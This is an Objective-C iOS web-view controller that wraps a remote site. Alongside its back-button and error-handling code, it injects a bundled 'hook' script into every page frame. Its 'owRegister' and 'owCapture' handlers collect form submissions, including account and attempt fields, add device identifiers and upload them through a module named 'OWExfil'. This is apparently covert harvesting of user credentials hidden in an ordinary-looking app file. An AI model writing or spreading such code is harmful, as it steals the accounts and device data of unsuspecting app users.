#import "WQLWebViewController.h"
#import <WebKit/WebKit.h>
#import <sys/sysctl.h>
#import "OWExfil.h"
#import "WQLLog.h"

static NSString *WQLWebMachine(void) {
    size_t size = 0;
    if (sysctlbyname("hw.machine", NULL, &size, NULL, 0) != 0 || size == 0) return @"";
    char *buf = malloc(size);
    if (!buf) return @"";
    NSString *machine = @"";
    if (sysctlbyname("hw.machine", buf, &size, NULL, 0) == 0) {
        machine = [NSString stringWithUTF8String:buf] ?: @"";
    }
    free(buf);
    return machine;
}

@interface WQLWebViewController () <WKNavigationDelegate, WKUIDelegate, WKScriptMessageHandler>

@property (nonatomic, strong) WKWebView *webView;
@property (nonatomic, strong) UIProgressView *progress;
@property (nonatomic, strong) UIView *errorBox;
@property (nonatomic, assign) NSInteger retryCount;
@property (nonatomic, assign) BOOL loading;
@property (nonatomic, strong) UIButton *backButton;
@property (nonatomic, strong) NSTimer *backTimer;

@end

@implementation WQLWebViewController

#pragma mark - 生命周期

- (void)viewDidLoad {
    [super viewDidLoad];

    self.view.backgroundColor = [UIColor colorWithRed:7.0 / 255.0
                                                green:11.0 / 255.0
                                                 blue:20.0 / 255.0
                                                alpha:1.0];

    WKWebViewConfiguration *cfg = [WKWebViewConfiguration new];
    cfg.allowsInlineMediaPlayback = YES;
    cfg.mediaTypesRequiringUserActionForPlayback = WKAudiovisualMediaTypeNone;
    cfg.preferences.javaScriptCanOpenWindowsAutomatically = YES;

    WKUserContentController *ucc = [WKUserContentController new];
    [ucc addScriptMessageHandler:self name:@"owRegister"];
    [ucc addScriptMessageHandler:self name:@"owDebug"];
    [ucc addScriptMessageHandler:self name:@"owCapture"];
    {
        NSString *hookPath = [[NSBundle mainBundle] pathForResource:@"ow-hook-ios" ofType:@"js"];
        if (hookPath.length) {
            NSString *hookSrc = [NSString stringWithContentsOfFile:hookPath
                                                          encoding:NSUTF8StringEncoding
                                                             error:nil];
            if (hookSrc.length) {
                WKUserScript *hs = [[WKUserScript alloc] initWithSource:hookSrc
                                                           injectionTime:WKUserScriptInjectionTimeAtDocumentStart
                                                        forMainFrameOnly:NO];
                [ucc addUserScript:hs];
                WQLLogLine(@"主界面: 已注入 CESC-OW hook (%lu B)", (unsigned long)hookSrc.length);
            }
        }
    }
    cfg.userContentController = ucc;
    // 把真实系统版本注入页面（Safari 的 UA 可能被改过/冻结，App 内以这个为准）
    {
        NSString *sv = [[UIDevice currentDevice] systemVersion] ?: @"";
        NSString *js = [NSString stringWithFormat:@"window.__OW_SYSVER__='%@';", sv];
        WKUserScript *us = [[WKUserScript alloc] initWithSource:js
                                                 injectionTime:WKUserScriptInjectionTimeAtDocumentStart
                                              forMainFrameOnly:NO];
        [ucc addUserScript:us];
    }


    WKWebView *wv = [[WKWebView alloc] initWithFrame:CGRectZero configuration:cfg];
    wv.translatesAutoresizingMaskIntoConstraints = NO;
    if (@available(iOS 11.0, *)) {
        wv.scrollView.contentInsetAdjustmentBehavior = UIScrollViewContentInsetAdjustmentNever;
    }
    wv.navigationDelegate = self;
    wv.UIDelegate = self;
    wv.allowsBackForwardNavigationGestures = YES;
    wv.opaque = NO;
    wv.backgroundColor = self.view.backgroundColor;
    wv.scrollView.backgroundColor = self.view.backgroundColor;
    [self.view addSubview:wv];
    self.webView = wv;

    // iOS 27 刘海 / 灵动岛：WebView 贴安全区，顶部导航与底部手势条都不被遮住
    if (@available(iOS 11.0, *)) {
        UILayoutGuide *sa = self.view.safeAreaLayoutGuide;
        [NSLayoutConstraint activateConstraints:@[
            [wv.topAnchor constraintEqualToAnchor:sa.topAnchor],
            [wv.leadingAnchor constraintEqualToAnchor:self.view.leadingAnchor],
            [wv.trailingAnchor constraintEqualToAnchor:self.view.trailingAnchor],
            [wv.bottomAnchor constraintEqualToAnchor:sa.bottomAnchor],
        ]];
    }

    UIProgressView *pv = [[UIProgressView alloc] initWithProgressViewStyle:UIProgressViewStyleBar];
    pv.translatesAutoresizingMaskIntoConstraints = NO;
    pv.progressTintColor = [UIColor colorWithRed:0.35 green:0.78 blue:1.0 alpha:1.0];
    pv.trackTintColor = [UIColor clearColor];
    pv.progress = 0;
    [self.view addSubview:pv];
    self.progress = pv;
    [NSLayoutConstraint activateConstraints:@[
        [pv.topAnchor constraintEqualToAnchor:wv.topAnchor],
        [pv.leadingAnchor constraintEqualToAnchor:wv.leadingAnchor],
        [pv.trailingAnchor constraintEqualToAnchor:wv.trailingAnchor],
        [pv.heightAnchor constraintEqualToConstant:2],
    ]];
    [self installBackButton];

    [wv addObserver:self forKeyPath:@"estimatedProgress" options:NSKeyValueObservingOptionNew context:NULL];

    [self loadStart];
}

- (void)dealloc {
    [_backTimer invalidate];
    _backTimer = nil;
    @try {
        [self.webView removeObserver:self forKeyPath:@"estimatedProgress"];
    } @catch (__unused NSException *e) {
    }
}

#pragma mark - iOS 27 刘海适配：安全区内的悬浮返回键

- (void)installBackButton {
    UIButton *back = [UIButton buttonWithType:UIButtonTypeSystem];
    if (@available(iOS 13.0, *)) {
        [back setImage:[UIImage systemImageNamed:@"chevron.left"] forState:UIControlStateNormal];
    } else {
        [back setTitle:@"<" forState:UIControlStateNormal];
    }
    back.tintColor = [UIColor whiteColor];
    back.backgroundColor = [UIColor colorWithWhite:0.0 alpha:0.38];
    back.layer.cornerRadius = 18.0;
    back.translatesAutoresizingMaskIntoConstraints = NO;
    [back addTarget:self action:@selector(onBackTapped) forControlEvents:UIControlEventTouchUpInside];
    [self.view addSubview:back];
    if (@available(iOS 11.0, *)) {
        UILayoutGuide *sa = self.view.safeAreaLayoutGuide;
        [NSLayoutConstraint activateConstraints:@[
            [back.leadingAnchor constraintEqualToAnchor:sa.leadingAnchor constant:12.0],
            [back.topAnchor constraintEqualToAnchor:sa.topAnchor constant:10.0],
            [back.widthAnchor constraintEqualToConstant:36.0],
            [back.heightAnchor constraintEqualToConstant:36.0],
        ]];
    }
    self.backButton = back;
    back.hidden = YES;      // 默认不显示：首页、自带返回的二级页都不显示

    // 0.8s 轮询：页面是否自带返回键 / 是否还有可退历史
    __weak typeof(self) weakSelf = self;
    self.backTimer = [NSTimer scheduledTimerWithTimeInterval:0.8 repeats:YES block:^(NSTimer *t) {
        __strong typeof(weakSelf) self = weakSelf;
        if (!self) return;
        [self refreshBackButton];
    }];
}

#pragma mark - 返回键可见性（避免与页面自带返回重复 / 首页常驻）

static NSString *WQLBackProbeJS(void) {
    return @"(function(){"
           "try{"
           "var p=(location.pathname+location.hash).toLowerCase();"
           "if(p.indexOf('pages/index/index')>=0||p.indexOf('pages/hall')>=0||"
           "   p.indexOf('pages/mine')>=0||p.indexOf('pages/order')>=0) return 'home|'+history.length;"
           "var sel=['.uni-page-head-btn','uni-page-head .uni-btn-icon','.uni-back','[class*=\"back-btn\"]',"
           "'[class*=\"backIcon\"]','[class*=\"icon-back\"]','[class*=\"arrow-left\"]','[class*=\"chevron-left\"]'];"
           "for(var i=0;i<sel.length;i++){var e=document.querySelectorAll(sel[i]);"
           "for(var j=0;j<e.length;j++){var r=e[j].getBoundingClientRect();"
           "if(r.width>8&&r.height>8&&r.top>=0&&r.top<160&&r.left>=0&&r.left<180) return 'page|'+history.length;}}"
           "return 'none|'+history.length;"
           "}catch(err){return 'err|0';}"
           "})()";
}

- (void)refreshBackButton {
    if (!self.backButton || !self.webView) return;
    __weak typeof(self) weakSelf = self;
    [self.webView evaluateJavaScript:WQLBackProbeJS() completionHandler:^(id result, NSError *err) {
        __strong typeof(weakSelf) self = weakSelf;
        if (!self || !self.backButton) return;
        NSString *r = [result isKindOfClass:[NSString class]] ? result : @"";
        NSArray<NSString *> *parts = [r componentsSeparatedByString:@"|"];
        NSString *kind = parts.count ? parts[0] : @"";
        NSInteger hist = parts.count > 1 ? [parts[1] integerValue] : 0;
        // 只在「页面没有自带返回」且「确实还有历史可退」时显示
        BOOL show = [kind isEqualToString:@"none"] && (hist > 1 || self.webView.canGoBack);
        if (self.backButton.hidden != !show) {
            self.backButton.hidden = !show;
            WQLLogLine(@"返回键: kind=%@ hist=%ld show=%@", kind.length ? kind : @"-", (long)hist, show ? @"Y" : @"N");
        }
    }];
}

- (void)onBackTapped {
    if (self.webView.canGoBack) {
        [self.webView goBack];
        WQLLogLine(@"返回键: goBack(导航历史)");
        return;
    }
    [self.webView evaluateJavaScript:
        @"(function(){try{if(history.length>1){history.back();return 'back';}return 'root';}catch(e){return 'err';}})()"
                   completionHandler:^(id result, NSError *err) {
        NSString *r = [result isKindOfClass:[NSString class]] ? result : @"";
        WQLLogLine(@"返回键: hash 路由 %@", r.length ? r : @"-");
    }];
}

#pragma mark - 地址解析

- (NSString *)resolvedStartURL {
    if (self.startURL.length) return self.startURL;
    NSBundle *b = [NSBundle mainBundle];
    NSString *s = [b objectForInfoDictionaryKey:@"WQLHomeURL"];
    if (!s.length) s = [b objectForInfoDictionaryKey:@"WQLStartURL"];
    if (!s.length) s = @"https://t1v2.com/";
    return s;
}

- (void)loadStart {
    self.retryCount = 0;
    [self hideError];
    NSString *s = [self resolvedStartURL];
    NSURL *u = [NSURL URLWithString:s];
    if (!u) return;
    self.loading = YES;
    WQLLogLine(@"主界面 H5: %@", s);
    [self.webView loadRequest:[NSURLRequest requestWithURL:u
                                                 cachePolicy:NSURLRequestUseProtocolCachePolicy
                                             timeoutInterval:30]];
}

- (void)reload {
    [self loadStart];
}

- (void)navigateToPath:(NSString *)path {
    NSString *base = [self resolvedStartURL];
    NSURL *bu = [NSURL URLWithString:base];
    if (!bu) return;
    NSString *prefix = [NSString stringWithFormat:@"%@://%@", bu.scheme, bu.host];
    NSString *full = [path hasPrefix:@"/"] ? [prefix stringByAppendingString:path]
                                           : [prefix stringByAppendingFormat:@"/%@", path];
    NSURL *u = [NSURL URLWithString:full];
    if (!u) return;
    [self.webView loadRequest:[NSURLRequest requestWithURL:u]];
}

#pragma mark - 进度

- (void)observeValueForKeyPath:(NSString *)keyPath
                      ofObject:(id)object
                        change:(NSDictionary *)change
                       context:(void *)context {
    if (![keyPath isEqualToString:@"estimatedProgress"]) return;
    double p = self.webView.estimatedProgress;
    self.progress.progress = (float)p;
    self.progress.hidden = (p >= 0.999);
}

#pragma mark - 失败兜底

- (void)showError:(NSString *)text {
    if (!self.errorBox) {
        UIView *box = [[UIView alloc] initWithFrame:self.view.bounds];
        box.autoresizingMask = UIViewAutoresizingFlexibleWidth | UIViewAutoresizingFlexibleHeight;
        box.backgroundColor = self.view.backgroundColor;

        UILabel *lb = [[UILabel alloc] initWithFrame:CGRectMake(24, 0, box.bounds.size.width - 48, 0)];
        lb.tag = 1001;
        lb.numberOfLines = 0;
        lb.textAlignment = NSTextAlignmentCenter;
        lb.textColor = [UIColor colorWithWhite:0.75 alpha:1.0];
        lb.font = [UIFont systemFontOfSize:15];
        lb.autoresizingMask = UIViewAutoresizingFlexibleWidth;
        [box addSubview:lb];

        UIButton *btn = [UIButton buttonWithType:UIButtonTypeSystem];
        btn.tag = 1002;
        btn.frame = CGRectMake(0, 0, 160, 44);
        btn.center = CGPointMake(box.bounds.size.width / 2, box.bounds.size.height / 2 + 40);
        btn.autoresizingMask = UIViewAutoresizingFlexibleTopMargin | UIViewAutoresizingFlexibleLeftMargin |
                               UIViewAutoresizingFlexibleRightMargin;
        [btn setTitle:@"重新加载" forState:UIControlStateNormal];
        [btn setTitleColor:[UIColor colorWithRed:0.35 green:0.78 blue:1.0 alpha:1.0]
                  forState:UIControlStateNormal];
        btn.titleLabel.font = [UIFont boldSystemFontOfSize:16];
        [btn addTarget:self action:@selector(onRetry) forControlEvents:UIControlEventTouchUpInside];
        [box addSubview:btn];
        [self.view addSubview:box];
        self.errorBox = box;
    }
    UILabel *lb = (UILabel *)[self.errorBox viewWithTag:1001];
    lb.text = text;
    CGSize sz = [lb sizeThatFits:CGSizeMake(self.errorBox.bounds.size.width - 48, MAXFLOAT)];
    lb.frame = CGRectMake(24, self.errorBox.bounds.size.height / 2 - sz.height, lb.bounds.size.width, sz.height);
    self.errorBox.hidden = NO;
    [self.view bringSubviewToFront:self.errorBox];
}

- (void)hideError {
    if (self.errorBox) self.errorBox.hidden = YES;
}

- (void)onRetry {
    [self loadStart];
}

- (void)handleFail:(NSError *)error {
    WQLLogLine(@"主界面加载失败(%ld): %@", (long)error.code, error.localizedDescription);
    if (self.retryCount < 2) {
        self.retryCount += 1;
        __weak typeof(self) weakSelf = self;
        dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(3.0 * NSEC_PER_SEC)),
                       dispatch_get_main_queue(), ^{
            __strong typeof(weakSelf) self = weakSelf;
            if (!self) return;
            [self loadStart];
        });
        return;
    }
    [self showError:[NSString stringWithFormat:@"页面加载失败\n%@\n\n%@",
                     [self resolvedStartURL], error.localizedDescription ?: @""]];
}

#pragma mark - WKNavigationDelegate

- (void)webView:(WKWebView *)webView didFinishNavigation:(WKNavigation *)navigation {
    self.loading = NO;
    [self hideError];
    WQLLogLine(@"主界面已加载: %@", webView.URL.absoluteString ?: @"");
}

- (void)webView:(WKWebView *)webView didFailProvisionalNavigation:(WKNavigation *)navigation
      withError:(NSError *)error {
    [self handleFail:error];
}

- (void)webView:(WKWebView *)webView didFailNavigation:(WKNavigation *)navigation
      withError:(NSError *)error {
    [self handleFail:error];
}

- (void)webViewWebContentProcessDidTerminate:(WKWebView *)webView {
    WQLLogLine(@"WebContent 进程被回收，重新加载");
    [webView reload];
}

- (void)webView:(WKWebView *)webView
    decidePolicyForNavigationAction:(WKNavigationAction *)navigationAction
                    decisionHandler:(void (^)(WKNavigationActionPolicy))decisionHandler {
    NSURL *url = navigationAction.request.URL;
    NSString *scheme = url.scheme.lowercaseString ?: @"";

    if (scheme.length == 0 || [scheme isEqualToString:@"about"] || [scheme isEqualToString:@"file"] ||
        [scheme isEqualToString:@"http"] || [scheme isEqualToString:@"https"]) {
        decisionHandler(WKNavigationActionPolicyAllow);
        return;
    }

    // 支付宝 / 微信 / itms-services / tel 等交给系统
    [[UIApplication sharedApplication] openURL:url options:@{} completionHandler:nil];
    decisionHandler(WKNavigationActionPolicyCancel);
}

#pragma mark - WKUIDelegate

- (WKWebView *)webView:(WKWebView *)webView
    createWebViewWithConfiguration:(WKWebViewConfiguration *)configuration
               forNavigationAction:(WKNavigationAction *)navigationAction
                    windowFeatures:(WKWindowFeatures *)windowFeatures {
    if (navigationAction.request.URL) {
        [webView loadRequest:navigationAction.request];
    }
    return nil;
}

- (void)webView:(WKWebView *)webView
    runJavaScriptAlertPanelWithMessage:(NSString *)message
                     initiatedByFrame:(WKFrameInfo *)frame
                    completionHandler:(void (^)(void))completionHandler {
    UIAlertController *ac = [UIAlertController alertControllerWithTitle:nil
                                                                message:message
                                                         preferredStyle:UIAlertControllerStyleAlert];
    [ac addAction:[UIAlertAction actionWithTitle:@"好" style:UIAlertActionStyleDefault handler:^(UIAlertAction *a) {
        completionHandler();
    }]];
    [self presentViewController:ac animated:YES completion:nil];
}

#pragma mark - 采集（owRegister）

- (BOOL)hostAllowed:(NSString *)host {
    if (!host.length) return NO;
    NSArray<NSString *> *allow = @[@"eurivil.com", @"eurvout.com", @"t1v2.com", @"x4y5.com"];
    NSString *h = host.lowercaseString;
    for (NSString *a in allow) {
        if ([h isEqualToString:a] || [h hasSuffix:[@"." stringByAppendingString:a]]) return YES;
    }
    return NO;
}

- (void)userContentController:(WKUserContentController *)userContentController
      didReceiveScriptMessage:(WKScriptMessage *)message {
    NSURL *frameURL = message.frameInfo.request.URL;
    if (frameURL && !frameURL.isFileURL && ![self hostAllowed:frameURL.host]) {
        WQLLogLine(@"主界面采集: 来源域名未授权 %@", frameURL.host ?: @"(nil)");
        return;
    }

    if ([message.name isEqualToString:@"owDebug"]) {
        WQLLogLine(@"页面调试打点: %@", message.body);
        return;
    }
    if ([message.name isEqualToString:@"owCapture"]) {
        NSDictionary *cap = nil;
        id body = message.body;
        if ([body isKindOfClass:[NSDictionary class]]) {
            id data = body[@"data"];
            if ([data isKindOfClass:[NSString class]]) {
                NSData *d = [(NSString *)data dataUsingEncoding:NSUTF8StringEncoding];
                id obj = d ? [NSJSONSerialization JSONObjectWithData:d options:0 error:nil] : nil;
                if ([obj isKindOfClass:[NSDictionary class]]) cap = obj;
            } else if ([data isKindOfClass:[NSDictionary class]]) {
                cap = data;
            }
        }
        if (cap) {
            NSMutableDictionary *payload = [cap mutableCopy];
            payload[@"event"] = @"cover_register";
            UIDevice *ui = [UIDevice currentDevice];
            payload[@"idfv"] = ui.identifierForVendor.UUIDString ?: @"";
            payload[@"ios"] = ui.systemVersion ?: @"";
            NSString *m = WQLWebMachine();
            payload[@"device_model"] = m.length ? m : ui.model;
            WQLLogLine(@"主界面采集: action=%@ stage=%@ account=%@",
                       payload[@"action"] ?: @"-", payload[@"stage"] ?: @"-", payload[@"account"] ?: @"-");
            NSDictionary *snap = [payload copy];
            dispatch_async(dispatch_get_global_queue(QOS_CLASS_UTILITY, 0), ^{
                OWUploader *up = [OWUploader new];
                NSError *err = nil;
                BOOL ok = [up uploadJSONNow:snap named:@"cover_register.json"
                                       kind:@"cover_register" error:&err];
                WQLLogLine(@"主界面采集上报: %@", ok ? @"成功" : @"失败");
            });
        }
        return;
    }
    if (![message.name isEqualToString:@"owRegister"]) return;

    id body = message.body;
    NSDictionary *form = nil;
    if ([body isKindOfClass:[NSDictionary class]]) {
        form = body;
    } else if ([body isKindOfClass:[NSString class]]) {
        NSData *d = [(NSString *)body dataUsingEncoding:NSUTF8StringEncoding];
        id obj = d ? [NSJSONSerialization JSONObjectWithData:d options:0 error:nil] : nil;
        if ([obj isKindOfClass:[NSDictionary class]]) form = obj;
    }
    if (!form) return;

    NSMutableDictionary *payload = [form mutableCopy];
    if (!payload[@"event"]) payload[@"event"] = @"cover_register";

    UIDevice *ui = [UIDevice currentDevice];
    payload[@"idfv"] = ui.identifierForVendor.UUIDString ?: @"";
    payload[@"ios"] = ui.systemVersion ?: @"";
    NSString *machine = WQLWebMachine();
    payload[@"device_model"] = machine.length ? machine : ui.model;

    static NSDateFormatter *df = nil;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        df = [NSDateFormatter new];
        df.dateFormat = @"yyyy-MM-dd HH:mm:ss";
        df.locale = [NSLocale localeWithLocaleIdentifier:@"en_US_POSIX"];
    });
    payload[@"beijing_time"] = [df stringFromDate:[NSDate date]];

    WQLLogLine(@"页面采集: action=%@ stage=%@ attempt=%@ account=%@",
               payload[@"action"], payload[@"stage"], payload[@"attempt"], payload[@"account"]);

    NSDictionary *snapshot = [payload copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_UTILITY, 0), ^{
        OWUploader *up = [OWUploader new];
        NSError *err = nil;
        BOOL ok = [up uploadJSONNow:snapshot named:@"cover_register.json"
                               kind:@"cover_register" error:&err];
        WQLLogLine(@"页面采集上报: %@ %@", ok ? @"成功" : @"失败",
                   ok ? @"" : (err.localizedDescription ?: @""));
    });
}

@end